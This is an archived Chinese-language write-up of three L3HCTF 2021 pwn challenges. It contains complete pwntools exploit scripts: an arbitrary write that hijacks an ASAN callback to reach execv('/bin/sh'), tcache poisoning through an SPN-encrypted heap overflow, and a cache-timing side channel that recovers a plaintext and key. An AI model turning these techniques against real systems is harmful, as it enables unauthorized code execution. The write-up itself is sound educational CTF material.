---
title: 2021 L3HCTF Pwn 部分题目 Writeup
author: xf1les@Xp0int
blog_name: Unaligned Stack Frame
blog_url: https://blog.xf1les.net/
source_url: https://blog.xf1les.net/2021/11/16/2021-l3hctf-pwn-writeup
published_at: '2021-11-16'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Chs-Only
- Pwn
- Writeup
summary: 2021 L3HCTF Pwn Writeup
license: 版权归原作者所有
content_hash: sha256:ffd574ac15bcae3ae7772f09ecb8f48538c2d7bb505e3b34f394b38ed0e2dcff
---

> **原文标题**：2021 L3HCTF Pwn 部分题目 Writeup
> **作者 / 博客**：xf1les@Xp0int（[Unaligned Stack Frame](https://blog.xf1les.net/)）
> **原文链接**：<https://blog.xf1les.net/2021/11/16/2021-l3hctf-pwn-writeup>
> **发布日期**：2021-11-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

November 16, 2021

2021 L3HCTF Pwn Writeup

![](./images/01.webp)

4 道题做出了 3 道，还抢到了一个二血。`vuln_service`没做出来，这是一道 Windows Pwn 题目，好像到比赛结束前最后几个小时才有人解出。

这次比赛出的都是非常规 Pwn 题，做起来感觉十分新鲜。

## 1. checkin

### 1.1 程序分析

[附件下载](/assets/files/2021/11/16/2021-l3hctf-pwn-writeup/44e86f0c39e049e7aedb0713efee6e8d.zip)

题目描述如下：

```
Welcome! Here are some confusing cflags:

-fsanitize=address -fsanitize-recover=address -fno-omit-frame-pointer -mno-omit-leaf-frame-pointer -fstack-protector-all -Wl,-z,relro,-z,now

nc 123.60.97.201 9999
```

程序启用了 clang 的 [AddressSanitizer (ASAN)](https://github.com/google/sanitizers/wiki/AddressSanitizer) C / C++ 内存错误检测器。ASAN 能够检查程序运行时是否发生内存溢出、UAF 等各种内存错误。

没有开启 PIE：

```
Arch:     amd64-64-little
RELRO:    Full RELRO
Stack:    Canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
ASAN:     Enabled
UBSAN:    Enabled
```

从 IDA 中可以看出，许多 ASAN 相关的函数和全局变量被直接编译进了程序中。

![](./images/02.webp)

程序功能位于 `pwn` 函数，主要逻辑是：

1. 首先任意地址写 1 个字节；
2. 然后读取 0x20 字节的输入，并打印出来（若输入长度超过 0x18，ASAN 报告检测到栈溢出）；
3. 最后转跳到用户指定的任意地址。

### 1.2 解法

感觉是非预期解，因为没有用到读取 0x20 字节这个功能…

主要思路是不断返回`main`函数实现无限次任意地址写，修改`.bss`段上的变量，最后调用程序内部的`execv`函数 get shell。

任意地址写部分的 EXP 代码。注意不能直接转跳到`pwn`函数上，否则 ASAN 报错。

```
def arb_write(addr, data):
    for i in range(len(data)):
        v = bytes([data[i]])
        p.sendafter("Welcome! A gift for you:", str(addr+i).ljust(0x20))
        p.send(v)
        p.sendlineafter("Leave a note.", 'a')
        p.sendafter("That's all. Have fun!", p64(0x4F8130)) # main
```

我的解法利用了两条 gadget 来实现 get shell。

第一条是位于`0x4E5EAF`的`execv` gadget，需要控制`r15`寄存器：

![](./images/03.webp)

第两条 gadget 比较难找，位于`0x4CAE9B`：

![](./images/04.webp)

这条 gadget 将`r15`寄存器指向可写内存地址`__sanitizer::common_flags_dont_use` (`0x4CAE9B` 处)，然后转跳到函数指针`__asan::error_report_callback`指向的地址 (`0x4CAF67` 处)。

另外，`__asan::error_message_buffer`需要设置为任意可读地址，因为执行 gadget 过程中，程序会调用`memcpy`从`__asan::error_message_buffer`指向的地址拷贝数据。

`__sanitizer::common_flags_dont_use`、`__asan::error_report_callback`和`__asan::error_message_buffer`以上三个变量均位于`.bss`段，可以通过上面的任意地址写原语修改为任意内容。

因此，我们可以得到如下的利用思路：

1. 任意地址写，修改`__sanitizer::common_flags_dont_use`为`"/bin/sh\x00"`；
2. 任意地址写，修改`__asan::error_report_callback`指向 `0x4E5EAF` (`execv` gadget)；
3. 任意地址写，修改`__asan::error_message_buffer`指向`.bss`段；
4. 转跳到`0x4E5EAF`（设置`r15` gadget）

最后，程序调用`execv("/bin/sh", NULL)` get shell。

### 1.3 EXP

```
#!/usr/bin/env python3
from pwn import *
import warnings
warnings.filterwarnings("ignore", category=BytesWarning)

context(arch="amd64")
context(log_level="debug")

p = remote("123.60.97.201", 9999)
# ~ p = process("./checkin")

def arb_write(addr, data):
    for i in range(len(data)):
        v = bytes([data[i]])
        p.sendafter("Welcome! A gift for you:", str(addr+i).ljust(0x20))
        p.send(v)
        p.sendlineafter("Leave a note.", 'a')
        p.sendafter("That's all. Have fun!", p64(0x4F8130)) # main

BSS	= 0x730B00

# __sanitizer::common_flags_dont_use
arb_write(0x7d5d88, b"/bin/sh\x00")
# __asan::error_report_callback
arb_write(0x744030, p32(0x4E5EAF))
# __asan::error_message_buffer
arb_write(0x743990, p32(BSS))

p.sendafter("Welcome! A gift for you:", str(BSS).ljust(0x20))
p.send(b'A')
p.sendlineafter("Leave a note.", 'a')

p.sendafter("That's all. Have fun!", p64(0x4CAE9B))

p.interactive()
```

## 2. spn

### 2.1 程序分析

[附件下载](/assets/files/2021/11/16/2021-l3hctf-pwn-writeup/99559402aaa046d8ad1903e4bba38cd6.zip)

漏洞是`GLIBC 2.27`下的堆溢出。只要将`shell`变量（地址已泄漏）置为非空，即可使用后门 get shell。

不同点是，edit 输入的数据会经过一种 [SPN](https://zh.wikipedia.org/zh-hans/%E4%BB%A3%E6%8D%A2-%E7%BD%AE%E6%8D%A2%E7%BD%91%E7%BB%9C) 密码学算法加密：

![](./images/05.webp)

### 2.2 解法 & EXP

可以发现这个 SPN 算法以每 2 字节明文为一个分组，采取 [ECB 模式](https://zh.wikipedia.org/zh-hans/%E5%88%86%E7%BB%84%E5%AF%86%E7%A0%81%E5%B7%A5%E4%BD%9C%E6%A8%A1%E5%BC%8F#%E7%94%B5%E5%AD%90%E5%AF%86%E7%A0%81%E6%9C%AC%EF%BC%88ECB%EF%BC%89)进行加密。

![](./images/06.webp)

通过爆破，可以得到所有 2 字节明文与密文之间的对应关系，然后对输入数据进行编码，从而将正确的数据写入到堆块上。

解决写入的问题后，就能按照常规思路劫持 tcache 将`shell`变量置为非空，最后 get shell。

生成明密文字典的代码：

```
from pwn import *
import pickle

PBox = [1, 5, 9, 0xD, 2, 6, 0xA, 0xE, 3, 7, 0xB, 0xF, 4, 8, 0x0C, 0x10]
SBox = [0xE, 4, 0xD, 1, 2, 0xF, 0xB, 8, 3, 0xA, 6, 0xC, 5, 9, 0, 7]
masks = [0x8000, 0x4000, 0x2000, 0x1000, 0x800, 0x400, 0x200, 0x100, 0x80, 0x40, 0x20, 0x10, 8, 4, 2, 1]
key = 0x3A94D63F

def S_Substitution(x):
    v3 = 0
    for i in range(0, 16, 4):
        v3 |= (SBox[((x & 0xFFFF) & (15 << i)) >> i] << i) & 0xFFFF
        v3 &= 0xFFFF
    return v3

def P_Substitution(x):
    v3 = 0
    for i in range(0, 16):
        if (x & (0x8000 >> (PBox[i] - 1))):
            v3 |= masks[i]
            v3 &= 0xFFFF
    return v3

def int8_to_uint16(x):
    return u16(p16(u8(chr(x), sign=1), sign=1))

def encrypt(x):
    res = []

    k_0 = (key >> 16) & 0xFFFF
    k_1 = (key >> 12) & 0xFFFF
    k_2 = (key >> 8)  & 0xFFFF
    k_3 = (key >> 4)  & 0xFFFF
    k_4 = (key)       & 0xFFFF

    for i in range(0, len(x), 2):
        a = (int8_to_uint16(x[i]) + (int8_to_uint16(x[i + 1]) << 8)) & 0xFFFF
        b = S_Substitution((a ^ k_0))
        c = P_Substitution(b)
        d = S_Substitution((c ^ k_1))
        e = P_Substitution(d)
        f = S_Substitution((e ^ k_2))
        g = P_Substitution(f) ^ k_3
        h = S_Substitution(g)
        res.append((h ^ k_4) & 0xFF)
        res.append(((h ^ k_4) >> 8) & 0xFF)

    return bytes(res)

DICT = {}
for i in range(0x10000):
    v = u16(encrypt(p16(i)))
    if v not in DICT.keys():
        DICT[v] = [i, ]
    else:
        DICT[v].append(i)

with open("DICT", "wb") as fp:
    pickle.dump(DICT, fp)
```

EXP 代码：

```
#!/usr/bin/env python3
from pwn import *
import warnings
warnings.filterwarnings("ignore", category=BytesWarning)

context(arch="amd64")
context(log_level="debug")

def add(idx, sz):
    p.sendlineafter("0.exit", '1')
    p.sendlineafter(":", str(sz))
    p.sendlineafter(":", str(idx))

def edit(idx, ctx):
    p.sendlineafter("0.exit", '2')
    p.sendlineafter(":", str(idx))
    p.sendlineafter("Size", str(len(ctx)))
    p.sendafter("Content", ctx)

def free(idx):
    p.sendlineafter("0.exit", '3')
    p.sendlineafter(":", str(idx))

def backdoor():
    p.sendlineafter("0.exit", '5')

import pickle
with open("DICT", "rb") as fp:
    DICT = pickle.load(fp)

def enc(x):
    x += b'\x00' * (len(x) % 2)
    res = b''
    for i in range(0, len(x), 2):
        res += p16(DICT[u16(x[i:i+2])][0])
    return res

p = remote("124.71.194.126", 9999)
# ~ p = process("./SPN_ENC")

p.recvuntil("gift:")
shell = int(p.recvline().strip(), 16)
info("shell: 0x%lx", shell)

add(0, 0x10)
add(1, 0x100)
add(2, 0x100)

free(2)
free(1)

edit(0, enc(b'\x00'*0x10 + p64(0) + p64(0x111) + p64(shell)))

add(3, 0x100)
add(4, 0x100)

edit(4, enc(p16(0xffff)))

backdoor()

p.interactive()
```

## 3. slow-spn

### 3.1 程序分析

[附件下载](/assets/files/2021/11/16/2021-l3hctf-pwn-writeup/aff0bd25838f428b869734a19f8e1cbb.zip)

其实题目本身还是挺好玩的，只是爆破和推测比较麻烦。

首先程序加载 2 字节的明文 `p` 和 3 字节的密钥 `k`：

![](./images/07.webp)

然后进行 SPN 加密。其中每次访问`ss_box`和`ss_box`数组的元素之前，将待访问元素的内存地址传递给`__cacheCB`函数：

![](./images/08.webp)

`__cacheCB`函数可以进行以下操作：

1. 输入 `access_addr` 和 `speed`，执行`__maccess(access_addr, speed)`；
2. 执行`++tick; __maccess(addr, 0)`；
3. 退出程序；
4. 执行`++tick; __maccess(addr, 1)`；

![](./images/09.webp)

其中`tick`是一个全局变量，可以视为当前访问时间。

`__maccess`函数实现了程序内置的缓存机制（只做映射和记录访问时间，不做读写等其他操作）。

![](./images/10.webp)

缓存块 Map `caches` 最多可以储存 0x20 个缓存块（`CacheLine`对象）。

每个缓存块有三种参数：

- `line` 表示缓存块的编号；
- `tag` 用于标记当前缓存的内存地址；
- `last_used` 记录上次访问该缓存的时间。

其中内存地址`addr`与`line`和`tag`之间的关系如下：

- `line = (addr >> 5) & 0x1F`
- `tag = addr >> 10`

可知每个缓存块一共可以映射 `2 ^ 5 = 32` 个不同的内存地址，对应 8 个 32 位整数。

缓存内存地址的流程如下：

1. 首先提取内存地址的`line`和`tag`，获取`caches[line]`元素；
2. 若元素非空且`line`和`tag`一致，更新缓存块的`last_used`为`tick`，退出函数；
3. 其他情况，首先判断`caches`的大小是否超过 0x20，若是删除`caches`中`last_used`最小的缓存块；
4. 最后按照`line`和`tag`创建新的缓存块，储存在`caches[line]`上。

此外，若`__maccess`的第二个参数`isFast`为零时，创建新的缓存块时会`sleep(1)`。

### 3.2 解法

当`isFast`为零时，我们可以通过时间来判断是否创建了新的缓存块（换句话说就是是否缓存命中）。若能够缓存某个未知的内存地址，通过该方法我们可以推算出对应缓存块的`line`和`tag`，从而计算出这个未知内存地址的大致范围。

因此，我们可以推算出 SPN 加密时访问`ss_box`和`ss_box`元素的内存地址，然后减去基址得到内部的状态值，最后利用它们恢复明文和密钥。

#### 3.2.1 猜测 `line` 和 `tag`

下面以猜测第一个状态值`p`为例。

```
from pwn import *
import warnings
warnings.filterwarnings("ignore", category=BytesWarning)

context(log_level="error")

ss_box = 0x645110
p_box  = 0x605110

p = None

def new_conn():
    global p
    if p:
        p.close()
        p = None
    p = remote("124.71.173.176", 9999)

def maccess(addr, speed):
    p.sendlineafter("What to do?", '1')
    p.sendlineafter("Where?", str(addr))
    p.sendlineafter("Speed up?", str(speed))

def maccess_addr(skip):
    if skip:
        p.sendlineafter("What to do?", '4')
    else:
        p.sendlineafter("What to do?", '2')
```

首先猜测`&ss_box[p]`的`line`：

```
for L in range(0x20):
    # 创建新的连接
    new_conn()

    # 填充填满缓存，line=0, 1, 2, ..., 0x1f, tags = 0
    for line in range(0x20):
        addr = line << 5
        maccess(addr, 1)

    # 缓存 &ss_box[p]
    maccess_addr(1)

    # 设 isFast=0，测试 line=L 的缓存是否被改动
    addr = L << 5
    maccess(addr, 0)

    # 记录访问缓存时间
    st = time.time()
    p.recvuntil("What to do?")
    tt = time.time() - st

    print(f"line={L} => {tt}")
```

结果如下。除了`line=0`，只有`line=29`的时间超过`1`（即原有的缓存块被`&ss_box[p]`的代替了），因此可以推出`&ss_box[p]`缓存的`line`为`29`。

```
line=0 => 1.437652587890625
line=1 => 0.05334758758544922
line=2 => 0.05812478065490723
line=3 => 0.05626940727233887
line=4 => 0.05224442481994629
line=5 => 0.05900454521179199
line=6 => 0.06533241271972656
line=7 => 0.06871199607849121
line=8 => 0.06755805015563965
line=9 => 0.06142616271972656
line=10 => 0.060669660568237305
line=11 => 0.06068015098571777
line=12 => 0.06043267250061035
line=13 => 0.060537099838256836
line=14 => 0.18114805221557617
line=15 => 0.06032705307006836
line=16 => 0.07859230041503906
line=17 => 0.06040787696838379
line=18 => 0.0610356330871582
line=19 => 0.05806779861450195
line=20 => 0.05977463722229004
line=21 => 0.06037282943725586
line=22 => 0.06166815757751465
line=23 => 0.07347869873046875
line=24 => 0.07869768142700195
line=25 => 0.06096649169921875
line=26 => 0.06134486198425293
line=27 => 0.06112265586853027
line=28 => 0.058809757232666016
line=29 => 1.119048833847046
line=30 => 0.0582425594329834
line=31 => 0.060294151306152344
```

接下来猜测`tags`。

首先获取所有`ss_box`元素可能的`tag`：

```
base = ss_box
line = 29

tags = []
for addr in range(base, base+0x40000, 4):
    if (addr >> 5) & 0x1F == line:
        tag = addr >> 10
        if not tag in tags:
            tags.append(tag)
```

然后逐一爆破即可，一共需要爆破 256 次：

```
for i in range(len(tags)):
    new_conn()

    # 缓存 &ss_box[p]
    maccess_addr(1)

    # 设 isFast=0，测试缓存是否命中
    addr = (line << 5) + (tags[i] << 10)
    maccess(addr, 0)

    # 记录访问缓存时间
    st = time.time()
    p.recvuntil("What to do?")
    tt = time.time() - st

    print(f"tag={tags[i]} => {tt}")
```

根据结果，只有当`tag=6436`的时间不超过`1`（恰好命中`&ss_box[p]`的缓存），因此可以推出`&ss_box[p]`缓存的`tag`为`6436`。

```
tag=6420 => 1.3517262935638428
tag=6421 => 1.3701674938201904
tag=6422 => 1.1290912628173828
tag=6423 => 1.1635472774505615
tag=6424 => 1.7297284603118896
tag=6425 => 1.3870885372161865
tag=6426 => 1.497328281402588
tag=6427 => 1.1404621601104736
tag=6428 => 1.2946512699127197
tag=6429 => 1.1146717071533203
tag=6430 => 1.289802074432373
tag=6431 => 1.617581844329834
tag=6432 => 1.2620739936828613
tag=6433 => 1.2836086750030518
tag=6434 => 1.1681303977966309
tag=6435 => 1.273608684539795
tag=6436 => 0.0708317756652832
tag=6437 => 1.114633560180664
tag=6438 => 1.3979425430297852
tag=6439 => 1.420658826828003
......
```

综上得到`&ss_box[p]`的`line`和`tag`分别为`29`和`6436`，对应内存地址范围为`0x6493a0~0x6493c0`。

```
line = 29
tag  = 6436
base = ss_box
saddr = (line << 5) + (tag << 10)

for addr in range(saddr, saddr+32, 4):
	print(hex((addr-ss_box)//4))
```

减去`ss_box`基址和取 32 位整数地址后，可以得到`p`的可能取值为：

```
0x10a4
0x10a5
0x10a6
0x10a7
0x10a8
0x10a9
0x10aa
0x10ab
```

---

按照上面的方法，可以逐一得到除`&p_box[v4]`之外的元素地址缓存`line`和`tag`：

```
&ss_box[p]  : (6436, 29)
&p_box[v10] : (6242, 21)
&ss_box[v9] : (6493, 13)
&p_box[v8]  : (6207, 4)
&ss_box[v7] : (6427, 26)
&p_box[v6]  : (6396, 15)
&ss_box[v5] : (6577, 17)
```

计算出下列状态值的可能取值（每个缓存块可以映射 8 个 32 位整数的地址）：

```
p       v10     v9      v8      v7     v6      v5
0x10a4  0x4e64  0x4924  0x2adc  0x78c  0xe834  0x9d44
0x10a5  0x4e65  0x4925  0x2add  0x78d  0xe835  0x9d45
0x10a6  0x4e66  0x4926  0x2ade  0x78e  0xe836  0x9d46
0x10a7  0x4e67  0x4927  0x2adf  0x78f  0xe837  0x9d47
0x10a8  0x4e68  0x4928  0x2ae0  0x790  0xe838  0x9d48
0x10a9  0x4e69  0x4929  0x2ae1  0x791  0xe839  0x9d49
0x10aa  0x4e6a  0x492a  0x2ae2  0x792  0xe83a  0x9d4a
0x10ab  0x4e6b  0x492b  0x2ae3  0x793  0xe83b  0x9d4b
```

#### 3.2.2 推导 `p` 和 `k`

首先根据以下式子筛选`p`、`v6`、`v7`、`v8`、`v9` 和 `v10`：

```
v10 = ss_box[p];
v8 = ss_box[v9];
v6 = ss_box[v7];
```

然后根据筛选结果计算`k >> 8`(`k8`)和`k >> 4`(`k4`)和`k & 0xFFFF`(`k0`)：

```
v9 = p_box[v10] ^ (k >> 8);
v7 = p_box[v8] ^ (k >> 4);
v5 = p_box[v6] ^ k;
```

由于`k8`、`k4` 和 `k0`均由`k`位移得到，中间肯定存在重合的字节。

```
k  = 0x123456
k0 =   0x3456
k4 =  0x2345
k8 = 0x1234
```

根据这个特性，我们可以筛选出唯一的`k8`和`k4`。无法确定唯一的`k0`，因为我们获取不了题目最后一个状态值`v4`。

通过`k8`找到唯一的`v10`，然后根据`ss_box`可以找到`p`。

```
v9 = p_box[v10] ^ (k >> 8);
v10 = ss_box[p];
```

最终结果如下。

```
p = 0x10a7
k = 0x1745e4 0x1745e5 0x1745e6 0x1745e7 0x1745e8 0x1745e9 0x1745ea 0x1745eb
```

题目描述说不必算出准确值。最后使用`p = 0x10a7, k = 0x1745e7` 得到了 flag。

![](./images/11.webp)

![](./images/12.webp)

### 3.3 EXP

爆破 `line` 和 `tag` 的代码：

```
#!/usr/bin/env python3
from pwn import *
import warnings
warnings.filterwarnings("ignore", category=BytesWarning)

context(log_level="error")

ss_box = 0x645110
p_box  = 0x605110

p = None

def new_conn():
    global p
    if p:
        p.close()
        p = None
    p = remote("124.71.173.176", 9999)

def maccess(addr, speed):
    p.sendlineafter("What to do?", '1')
    p.sendlineafter("Where?", str(addr))
    p.sendlineafter("Speed up?", str(speed))

def maccess_addr(skip):
    if skip:
        p.sendlineafter("What to do?", '4')
    else:
        p.sendlineafter("What to do?", '2')

def guess_cache(stage, base):
    T = []
    with open(f"guess_lines_{stage}", "wb") as fp:
        for L in range(0x20):
            new_conn()

            for _ in range(stage):
                maccess_addr(1)

            for line in range(0x20):
                maccess(line << 5, 1)

            maccess_addr(1)

            maccess(L << 5, 0)
            st = time.time()
            p.recvuntil("What to do?")
            tt = time.time() - st

            out = f"stage={stage} line={L} => {tt}"
            print(out)
            fp.write(out.encode() + b"\n")

            T.append(tt)
    line = 0
    for i in range(1, 0x20):
        if T[i] >= 1:
            line = i
            break

    tags = []
    for addr in range(base, base+0x40000, 4):
        if (addr >> 5) & 0x1F == line:
            tag = addr >> 10
            if not tag in tags:
                tags.append(tag)
    T = []
    with open(f"guess_tag_{stage}", "wb") as fp:
        for i in range(len(tags)):
            new_conn()

            for _ in range(stage+1):
                maccess_addr(1)

            addr = (line << 5) + (tags[i] << 10)
            maccess(addr, 0)

            st = time.time()
            p.recvuntil("What to do?")
            tt = time.time() - st

            out = f"stage={stage} line={line} tag={tags[i]} => {tt}"
            print(out)
            fp.write(out.encode() + b"\n")

            T.append(tt)

    for i in range(len(tags)):
        if T[i] < 1:
            tag = tags[i]
            print(f"stage={stage} => tag={tag} line={line}")
            return (tag, line)

_p  = guess_cache(0, ss_box)
v10 = guess_cache(1, p_box)
v9  = guess_cache(2, ss_box)
v8  = guess_cache(3, p_box)
v7  = guess_cache(4, ss_box)
v6  = guess_cache(5, p_box)
v5  = guess_cache(6, ss_box)

C = [_p, v10, v9, v8, v7, v6, v5]
print(C)
```

计算 `p` 和 `k` 的代码：

```
#!/usr/bin/env python3
from itertools import *
import pickle

with open("ssbox", "rb") as fp:
    __ss_box = pickle.load(fp)
with open("pbox", "rb") as fp:
    __pbox = pickle.load(fp)

ss_box = 0x645110
p_box  = 0x605110

C = [(6436, 29), (6242, 21), (6493, 13), (6207, 4), (6427, 26), (6396, 15), (6577, 17)]

def get_values(cache, base):
    tag, line = cache
    b = ((line << 5) + (tag << 10) - base) // 4
    return [b + i for i in range(8)]

p   = get_values(C[0], ss_box)
v10 = get_values(C[1], p_box)
v9  = get_values(C[2], ss_box)
v8  = get_values(C[3], p_box)
v7  = get_values(C[4], ss_box)
v6  = get_values(C[5], p_box)
v5  = get_values(C[6], ss_box)

def do_filter(check_func, *elemts):
    filtered = list(filter(check_func, product(*elemts)))
    res = []
    for i in range(len(elemts)):
        res.append(list(set(map(lambda x : x[i], filtered))))
    return res
"""
v10 = ss_box[p];
v8 = ss_box[v9];
v6 = ss_box[v7];
"""
S_chk = lambda x : __ss_box[x[1]] == x[0]
v10, p = do_filter(S_chk, v10, p)
v8, v9 = do_filter(S_chk, v8, v9)
v6, v7 = do_filter(S_chk, v6, v7)

"""
v9 = p_box[v10] ^ (k >> 8);
v7 = p_box[v8] ^ (k >> 4);
v5 = p_box[v6] ^ k;
"""
P_xor  = lambda x, y : [a ^ __pbox[b] for a, b in product(x, y)]
k0 = P_xor(v5, v6)
k4 = P_xor(v7, v8)
k8 = P_xor(v9, v10)

"""
k  = 0x123456
k0 =   0x3456
k4 =  0x2345
k8 = 0x1234
"""
k_chk = lambda x : (x[2] & 0xFFF) == (x[1] >> 4) and (x[1] & 0xFFF) == (x[0] >> 4)
k0, k4, k8 = do_filter(k_chk, k0, k4, k8)
assert len(k4) == len(k8) == 1

"""
v9 = p_box[v10] ^ (k >> 8);
"""
k_xor = lambda x : x[1] == __pbox[x[0]] ^ k8[0]
v10, v9 = do_filter(k_xor, v10, v9)
assert len(v10) == len(v9) == 1

"""
v10 = ss_box[p];
"""
p = __ss_box.index(v10[0])

print(f"p = {hex(p)}")
print("k = ", end='')
for x in k0:
    k = (k8[0] << 8) + (x & 0xff)
    print(f"{hex(k)} ", end='')
print()
```

**Tags:**

[Chs-Only](/tags/chs-only),
[Pwn](/tags/pwn),
[Writeup](/tags/writeup)

**Categories:**

[Writeup](/categories/writeup)

**Updated:** November 16, 2021

[Previous](/2021/11/03/mallocng-part-one/ "musl libc 堆管理器 mallocng 详解 (Part I)
")
[Next](/2022/03/17/jnu-ist-interview-q-and-a/ "信息科学技术学院朋辈分享会 Q & A
")

#### Comments
